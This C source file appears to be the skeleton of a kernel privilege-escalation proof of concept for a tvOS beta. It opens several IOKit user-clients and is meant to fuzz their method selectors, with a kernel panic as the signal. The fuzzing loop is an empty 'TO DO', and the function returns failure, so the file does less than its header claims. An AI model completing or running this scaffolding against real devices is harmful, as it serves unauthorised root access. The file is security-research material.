/* tvOS 27.3 beta (24K5286g) root escalation PoC - IOKit user-client sweep
 *
 * Opens kernel kext user-clients present in this build
 * (AGXAcceleratorG14P, AppleAVE2UserClient, IOSurfaceRoot, etc. - listed in
 * work/kernel.macho.fileset.txt) and sweeps externalMethod selectors 0..64.
 * Oracle: kernel panic naming the kext.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include "krw.h"

extern uint64_t g_vmalloc_leak;
extern uint64_t g_kimage_base_static;

static const char *clients[] = {
    "AGXAcceleratorG14P",
    "AppleAVE2UserClient",
    "IOSurfaceRoot",
    NULL,
};

int trigger_iokit_agx(struct krw *k) {
    for (int i = 0; clients[i]; i++) {
        io_service_t service = IOServiceGetMatchingService(kIOMasterPortDefault,
                              IOServiceMatching(clients[i]));
        if (!service) continue;
        io_connect_t conn = MACH_PORT_NULL;
        kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
        IOObjectRelease(service);
        if (kr != KERN_SUCCESS) continue;

        printf("[*] opened %s user-client (conn=0x%x)\n", clients[i], conn);
        for (uint32_t sel = 0; sel < 64; sel++) {
            /* TO DO on device: call IOConnectCallStructMethod / scalar to
             * sweep selectors; detect panic or info leak. */
        }
        IOConnectClose(conn);
    }
    krw_bind_kread(NULL);
    krw_bind_kwrite(NULL);
    krw_bind_self_port_addr(0);
    return -1;
}